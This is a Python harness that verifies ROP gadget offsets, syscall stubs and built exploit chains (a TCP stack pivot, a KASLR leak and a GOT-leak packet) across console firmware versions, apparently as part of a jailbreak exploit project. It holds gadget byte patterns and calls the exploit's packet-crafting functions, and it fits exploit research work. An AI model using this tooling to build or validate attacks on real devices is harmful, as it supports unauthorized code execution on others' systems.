#!/usr/bin/env python3
"""Unified offset and chain verification for all firmware versions.

Three verification tiers:
  1. NID  — resolves NID exports from SPRX symbol tables to confirm
            offsets point to the correct *function* (not just any function)
  2. Byte — reads instruction bytes at each address to confirm the right
            opcode pattern (gadget, PLT stub, syscall stub, prologue, etc.)
  3. Chain — builds the actual ROP chains and classifies every qword to
            confirm no unrecognized or hardcoded addresses leak through

Usage:
    python3 verify.py                     # all firmware, all tiers
    python3 verify.py --firmware 7.20     # single firmware
    python3 verify.py --tier nid          # NID only
    python3 verify.py --tier bytes        # byte patterns only
    python3 verify.py --tier chain        # chain structure only
"""
import argparse, struct, sys, os

sys.path.insert(0, os.path.dirname(__file__))
from offsets import SCENET, LC_GADGETS, LK_WRAPPERS, KERNEL

FIRMWARE_DIR = os.path.join(os.path.dirname(__file__), 'firmware')


# ═══════════════════════════════════════════════════════════════════
# SPRX parser
# ═══════════════════════════════════════════════════════════════════

def read_elf(path):
    """Read SPRX, return (raw_data, [(vaddr, file_offset, file_size)])."""
    with open(path, 'rb') as f:
        data = f.read()
    if data[:4] != b'\x7fELF':
        return None, []
    e_phoff = struct.unpack_from('<Q', data, 0x20)[0]
    e_phentsize = struct.unpack_from('<H', data, 0x36)[0]
    e_phnum = struct.unpack_from('<H', data, 0x38)[0]
    segs = []
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        if struct.unpack_from('<I', data, off)[0] == 1:  # PT_LOAD
            segs.append((
                struct.unpack_from('<Q', data, off + 16)[0],  # vaddr
                struct.unpack_from('<Q', data, off + 8)[0],   # file offset
                struct.unpack_from('<Q', data, off + 32)[0],  # file size
            ))
    return data, segs


def read_at(data, segs, vaddr, length):
    """Read bytes at a virtual address."""
    for sv, so, sf in segs:
        if sv <= vaddr < sv + sf:
            fo = so + (vaddr - sv)
            if fo + length <= len(data):
                return data[fo:fo + length]
    return None


def parse_exports(path):
    """Parse SPRX exports via ELF dynamic symbol table. Returns {nid_base: vaddr}."""
    with open(path, 'rb') as f:
        data = f.read()
    e_phoff = struct.unpack_from('<Q', data, 0x20)[0]
    e_phentsize = struct.unpack_from('<H', data, 0x36)[0]
    e_phnum = struct.unpack_from('<H', data, 0x38)[0]
    segs, dyn_fo, dyn_sz = [], 0, 0
    for i in range(e_phnum):
        off = e_phoff + i * e_phentsize
        p_type = struct.unpack_from('<I', data, off)[0]
        p_offset = struct.unpack_from('<Q', data, off + 8)[0]
        p_vaddr = struct.unpack_from('<Q', data, off + 16)[0]
        p_filesz = struct.unpack_from('<Q', data, off + 32)[0]
        if p_type == 1:
            segs.append((p_vaddr, p_offset, p_filesz))
        if p_type == 2:
            dyn_fo, dyn_sz = p_offset, p_filesz

    def va_to_fo(va):
        for sv, so, sf in segs:
            if sv <= va < sv + sf:
                return so + (va - sv)
        return None

    symtab_va = strtab_va = syment = 0
    for j in range(0, dyn_sz, 16):
        tag = struct.unpack_from('<q', data, dyn_fo + j)[0]
        val = struct.unpack_from('<Q', data, dyn_fo + j + 8)[0]
        if tag == 6: symtab_va = val
        elif tag == 5: strtab_va = val
        elif tag == 11: syment = val
        elif tag == 0: break
    if not (symtab_va and strtab_va and syment):
        return {}
    symtab_fo = va_to_fo(symtab_va)
    strtab_fo = va_to_fo(strtab_va)
    if symtab_fo is None or strtab_fo is None:
        return {}
    exports = {}
    for off in range(symtab_fo, len(data), syment):
        if off + syment > len(data):
            break
        st_name = struct.unpack_from('<I', data, off)[0]
        st_value = struct.unpack_from('<Q', data, off + 8)[0]
        if st_value == 0:
            continue
        name_fo = strtab_fo + st_name
        if name_fo >= len(data):
            break
        end = data.find(b'\x00', name_fo)
        if end == -1 or end > name_fo + 200:
            continue
        name = data[name_fo:end].decode('ascii', errors='replace')
        if '#' in name:
            nid = name.split('#')[0]
            if nid not in exports:
                exports[nid] = st_value
    return exports


# ═══════════════════════════════════════════════════════════════════
# Tier 1: NID verification
# ═══════════════════════════════════════════════════════════════════

NID_CHECKS = {
    'LwG8g3niqwA': ('LK', 'kernel_dlsym',  'sceKernelDlsym'),
    'NNtFaKJbPt0': ('LK', 'close_entry',   '_close'),
    'DRuBt2pvICk': ('LK', 'read',          '_read'),
    'FxVZqBAA7ks': ('LK', 'write',         '_write'),
    'TU-d9PfIHPM': ('LK', 'socket',        'socket'),
    '8zTFvBIAIN8': ('LC', 'memset_entry',   'memset'),
}


def verify_nids(fw):
    """Verify offsets against NID exports. Returns (passes, fails, failures)."""
    lk = LK_WRAPPERS[fw]
    lc = LC_GADGETS[fw]
    lk_path = os.path.join(FIRMWARE_DIR, fw, 'libkernel_sys.sprx')
    lc_path = os.path.join(FIRMWARE_DIR, fw, 'libSceLibcInternal.sprx')

    passes, fails, failures = 0, 0, []

    lk_exports = parse_exports(lk_path) if os.path.exists(lk_path) else {}
    lc_exports = parse_exports(lc_path) if os.path.exists(lc_path) else {}

    for nid, (lib, key, name) in NID_CHECKS.items():
        exports = lk_exports if lib == 'LK' else lc_exports
        d = lk if lib == 'LK' else lc
        nid_addr = exports.get(nid)
        current = d.get(key)
        if nid_addr is None or current is None:
            continue
        if current == nid_addr:
            passes += 1
        else:
            fails += 1
            failures.append(f'{lib} {key} ({name}): 0x{current:X} != NID 0x{nid_addr:X}')

    return passes, fails, failures


# ═══════════════════════════════════════════════════════════════════
# Tier 2: Byte verification
# ═══════════════════════════════════════════════════════════════════

GADGET_BYTES = {
    'pop_rdi':       (b'\x5f\xc3', 'pop rdi; ret'),
    'pop_rsi':       (b'\x5e\xc3', 'pop rsi; ret'),
    'pop_rdx':       (b'\x5a\xc3', 'pop rdx; ret'),
    'pop_rax':       (b'\x58\xc3', 'pop rax; ret'),
    'pop_rcx':       (b'\x59\xc3', 'pop rcx; ret'),
    'ret':           (b'\xc3', 'ret'),
    'pivot':         (b'\x48\x8b\x67\x38', 'mov rsp,[rdi+0x38]'),
    'store':         (b'\x48\x89\x07\xc3', 'mov [rdi],rax; ret'),
    'load_rdi':      (b'\x48\x8b\x07\xc3', 'mov rax,[rdi]; ret'),
    'pop_rbx_r14':   (b'\x5b\x41\x5e\xc3', 'pop rbx; pop r14; ret'),
    'call_rax':      (b'\xff\xd0', 'call rax'),
    'jmp_rax':       (b'\xff\xe0', 'jmp rax'),
    'mov_r8_rbx_call_rax': (b'\x49\x89\xd8\xff\xd0', 'mov r8,rbx; call rax'),
    'mov_r8_rbx_call_r14': (b'\x49\x89\xd8\x41\xff\xd6', 'mov r8,rbx; call r14'),
    'mov_rdx_rsi':   (b'\x48\x89\xf2', 'mov rdx,rsi'),
    'clean_syscall': (b'\x49\x89\xca\x0f\x05\xc3', 'mov r10,rcx; syscall; ret'),
}

SYSCALL_NRS = {
    'read': 3, 'write': 4, 'close': 6, 'getpid': 20,
    'recvfrom': 30, 'sendmsg': 28, 'socket': 97, 'connect': 98,
    'setsockopt': 105, 'fcntl': 92, 'mmap': 477, 'pipe2': 687,
    'socketpair': 135, '__sysctl': 202, 'sysctl': 202,
}


def verify_bytes(fw):
    """Verify instruction bytes at each offset. Returns (passes, fails, failures)."""
    sn, lc, lk = SCENET[fw], LC_GADGETS[fw], LK_WRAPPERS[fw]
    base_dir = os.path.join(FIRMWARE_DIR, fw)
    if not os.path.isdir(base_dir):
        return 0, 0, ['No firmware binaries']

    bins = {}
    for tag, name in [('SN','libSceNet.sprx'), ('LC','libSceLibcInternal.sprx'), ('LK','libkernel_sys.sprx')]:
        p = os.path.join(base_dir, name)
        bins[tag] = read_elf(p) if os.path.exists(p) else (None, [])

    p, f, fails = 0, 0, []

    def chk(lib, name, addr, kind, **kw):
        nonlocal p, f
        data, segs = bins[lib]
        if data is None:
            f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: no binary'); return

        if kind == 'gadget':
            gn = kw.get('gadget', name)
            if gn not in GADGET_BYTES: p += 1; return
            exp, desc = GADGET_BYTES[gn]
            act = read_at(data, segs, addr, len(exp))
            if act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            elif act == exp or (gn == 'mov_rdx_rsi' and act[:3] == exp[:3]): p += 1
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} != {exp.hex()} ({desc})')

        elif kind == 'plt':
            act = read_at(data, segs, addr, 2)
            if act == b'\xff\x25': p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} != ff25')

        elif kind == 'prologue':
            act = read_at(data, segs, addr, 4)
            if act == b'\x55\x48\x89\xe5': p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} != 554889e5')

        elif kind == 'syscall':
            act = read_at(data, segs, addr, 7)
            if act and act[:3] == b'\x48\xc7\xc0':
                nr = struct.unpack_from('<I', act, 3)[0]
                exp_nr = kw.get('nr')
                if exp_nr is not None and nr != exp_nr:
                    f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: syscall {nr} != {exp_nr}')
                else: p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act[:3].hex()} != 48c7c0')

        elif kind == 'func_or_syscall':
            act = read_at(data, segs, addr, 4)
            if act and (act == b'\x55\x48\x89\xe5' or act[:3] == b'\x48\xc7\xc0'): p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: {act.hex()} not prologue or syscall')

        elif kind == 'data':
            if read_at(data, segs, addr, 1) is not None: p += 1
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')

        elif kind == 'dispatcher':
            act = read_at(data, segs, addr, 64)
            pat = b'\x83\xbf\x00\x02\x00\x00\x01'
            if act and pat in act: p += 1
            elif act is None: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: unmapped')
            else: f += 1; fails.append(f'{lib} {name} @ 0x{addr:X}: no CMP [RDI+0x200],1')

    # SCENET
    chk('SN', 'dispatcher', sn['dispatcher'], 'dispatcher')
    for k in ('sendnotif', 'build_request', 'signal_eventloop', 'thread_exit',
              'sync_signal', 'set_sysctl', 'get_sysctl'):
        chk('SN', k, sn[k], 'prologue')
    for k in sorted(sn):
        if k.startswith('plt_'): chk('SN', k, sn[k], 'plt')
    for k in ('got_memset', 'got_close', 'sync_obj_ptr'):
        chk('SN', k, sn[k], 'data')
    if sn['got_close'] == sn['got_memset'] + 8: p += 1
    else: f += 1; fails.append(f'SN got_close != got_memset+8')

    # LC
    for k, v in lc.items():
        if v is None: continue
        if k in GADGET_BYTES: chk('LC', k, v, 'gadget', gadget=k)
        elif k == 'memset_entry': chk('LC', k, v, 'prologue')
        elif k == 'ret': chk('LC', k, v, 'gadget', gadget='ret')

    # LK
    for k in ('pop_rbx_r14', 'clean_syscall', 'mov_r8_rbx_call_r14'):
        if k in lk: chk('LK', k, lk[k], 'gadget', gadget=k)
    for k in sorted(lk):
        if k in ('pop_rbx_r14', 'clean_syscall', 'mov_r8_rbx_call_r14', 'close_entry', 'aio_wait_jop'):
            continue
        v = lk[k]
        if k in SYSCALL_NRS: chk('LK', k, v, 'syscall', nr=SYSCALL_NRS[k])
        elif k in ('kernel_dlsym', 'sysctlbyname'): chk('LK', k, v, 'prologue')
        elif k.startswith('aio_') or k in ('jitshm_create','jitshm_alias','pipe2','recvfrom','sendmsg','socketpair','fcntl'):
            chk('LK', k, v, 'func_or_syscall')
    if 'close_entry' in lk and 'close' in lk:
        if lk['close_entry'] == lk['close']: p += 1
        else: f += 1; fails.append(f'LK close_entry != close')

    return p, f, fails


# ═══════════════════════════════════════════════════════════════════
# Tier 3: Chain verification
# ═══════════════════════════════════════════════════════════════════

DUMMY_N, DUMMY_LC, DUMMY_LK = 0x820000000, 0x830000000, 0x810000000

def classify_qword(val, sn, lc, lk, N, LC, LK):
    if val == 0: return 'zero'
    if val < 0x100000: return 'constant'
    bs = struct.pack('<Q', val)
    if all(b == 0 or 0x20 <= b < 0x7f for b in bs) and any(0x20 <= b < 0x7f for b in bs):
        return 'string_data'
    if N <= val < N + 0x200000:
        off = val - N
        if any(isinstance(v, int) and v == off for v in sn.values()): return 'scenet'
        if 0x30000 <= off <= 0x50000: return 'scenet'
        return 'scenet_data'
    if LC <= val < LC + 0x200000:
        off = val - LC
        if any(isinstance(v, int) and v == off for v in lc.values()): return 'lc_gadget'
        pop_rdi = lc.get('pop_rdi', 0)
        if pop_rdi and off == pop_rdi + 1: return 'lc_gadget'
        if off == 0: return 'BUG'
        return 'UNKNOWN_LC'
    if LK <= val < LK + 0x200000:
        off = val - LK
        if any(isinstance(v, int) and v == off for v in lk.values()): return 'lk_func'
        return 'UNKNOWN_LK'
    if 0x80000000 <= val <= 0xFFFFFFFF: return 'constant32'
    return 'data_field'


def verify_chains(fw):
    """Build and verify ROP chains. Returns (passes, fails, failures)."""
    import io, contextlib
    import exploit
    from rop import set_firmware, wrap
    with contextlib.redirect_stdout(io.StringIO()):
        exploit._load_exploit_offsets(fw)
        set_firmware(fw)

    sn, lc, lk = SCENET[fw], LC_GADGETS[fw], LK_WRAPPERS[fw]
    N, LC, LK = DUMMY_N, DUMMY_LC, DUMMY_LK
    p, f, fails = 0, 0, []

    # TCP pivot
    try:
        from exploit import compute_chunk_off, DS_OFF
        txid = b'\xaa\xbb\xcc'
        cid = b'\x00' * 14
        iaid = struct.pack('>I', 0x12345678)
        with contextlib.redirect_stdout(io.StringIO()):
            pkt = exploit.craft_rop_overwrite(N, LC, LK, 0x64, 236, 244, txid, cid, iaid)
        ds_outer = 0x64 + DS_OFF
        rop_start = ds_outer + 0x214
        end = len(pkt)
        while end > rop_start + 8 and pkt[end-8:end] == b'\x00' * 8: end -= 8
        chain = bytes(pkt[rop_start:end])
        n_qw = len(chain) // 8
        bad = []
        for i in range(n_qw):
            v = struct.unpack_from('<Q', chain, i * 8)[0]
            cat = classify_qword(v, sn, lc, lk, N, LC, LK)
            if cat.startswith('UNKNOWN') or cat == 'BUG': bad.append((i, v, cat))
        if bad:
            f += 1; fails.append(f'TCP pivot: {len(bad)} bad qwords: {bad[:3]}')
        else:
            p += 1
    except Exception as e:
        f += 1; fails.append(f'TCP pivot build failed: {e}')

    # KASLR leak
    try:
        from kaslr_leak import build_kaslr_leak
        BUF = N + sn['buf_recv']
        chain = build_kaslr_leak(N, LC, LK, BUF + 0x50, BUF + 0x1000, BUF + 0x40000)
        payload = wrap(chain, BUF)
        n_qw = len(payload) // 8
        bad = []
        for i in range(n_qw):
            v = struct.unpack_from('<Q', payload, i * 8)[0]
            cat = classify_qword(v, sn, lc, lk, N, LC, LK)
            if cat.startswith('UNKNOWN') or cat == 'BUG': bad.append((i, v, cat))
        if bad:
            f += 1; fails.append(f'KASLR leak: {len(bad)} bad qwords: {bad[:3]}')
        else:
            p += 1
        if len(payload) > 0x500:
            f += 1; fails.append(f'KASLR leak too large: {len(payload)} > 1280')
    except Exception as e:
        f += 1; fails.append(f'KASLR leak build failed: {e}')

    # GOT leak packet
    try:
        txid = b'\xaa\xbb\xcc'
        cid = b'\x00' * 14
        iaid = struct.pack('>I', 0x12345678)
        with contextlib.redirect_stdout(io.StringIO()):
            pkt, chunk_off, *_ = exploit.craft_got_leak_direct(N, txid, cid, iaid)
        got_off = chunk_off + 0x348
        if got_off + 8 <= len(pkt):
            got_val = struct.unpack_from('<Q', pkt, got_off)[0]
            if got_val == N + sn['got_memset']: p += 1
            else: f += 1; fails.append(f'GOT target mismatch: 0x{got_val:X}')
        else:
            f += 1; fails.append(f'GOT target offset past packet')
    except Exception as e:
        f += 1; fails.append(f'GOT leak build failed: {e}')

    return p, f, fails


# ═══════════════════════════════════════════════════════════════════
# Main
# ═══════════════════════════════════════════════════════════════════

def main():
    ap = argparse.ArgumentParser(description='Unified exploit verification')
    ap.add_argument('--firmware', '-f', default=None)
    ap.add_argument('--tier', '-t', choices=['nid', 'bytes', 'chain', 'all'], default='all')
    args = ap.parse_args()

    fw_list = [args.firmware] if args.firmware else sorted(
        SCENET.keys(), key=lambda x: [int(p) for p in x.split('.')])

    tiers = ['nid', 'bytes', 'chain'] if args.tier == 'all' else [args.tier]
    tier_funcs = {'nid': verify_nids, 'bytes': verify_bytes, 'chain': verify_chains}

    total_p, total_f = 0, 0
    all_fails = []

    hdr = f'{"FW":8s}'
    for t in tiers: hdr += f' {"  "+t:>10s}'
    hdr += '  STATUS'
    print(hdr)
    print('-' * (12 + 10 * len(tiers) + 10))

    for fw in fw_list:
        base_dir = os.path.join(FIRMWARE_DIR, fw)
        if not os.path.isdir(base_dir):
            print(f'{fw:8s}' + '         -' * len(tiers) + '  SKIP')
            continue

        row = f'{fw:8s}'
        fw_ok = True
        for t in tiers:
            p, f, failures = tier_funcs[t](fw)
            total_p += p
            total_f += f
            if f > 0:
                fw_ok = False
                row += f' {p:4d}/{f:2d}F '
                all_fails.extend([(fw, t, msg) for msg in failures])
            else:
                row += f' {p:4d}  OK'
        row += f'  {"PASS" if fw_ok else "FAIL"}'
        print(row)

    print('-' * (12 + 10 * len(tiers) + 10))
    status = 'ALL PASS' if total_f == 0 else f'{total_f} FAILURES'
    print(f'{"TOTAL":8s} {total_p:5d} pass, {total_f:3d} fail — {status}')

    if all_fails:
        print(f'\n=== FAILURES ===')
        for fw, tier, msg in all_fails:
            print(f'  [{fw}][{tier}] {msg}')

    return 0 if total_f == 0 else 1


if __name__ == '__main__':
    sys.exit(main())
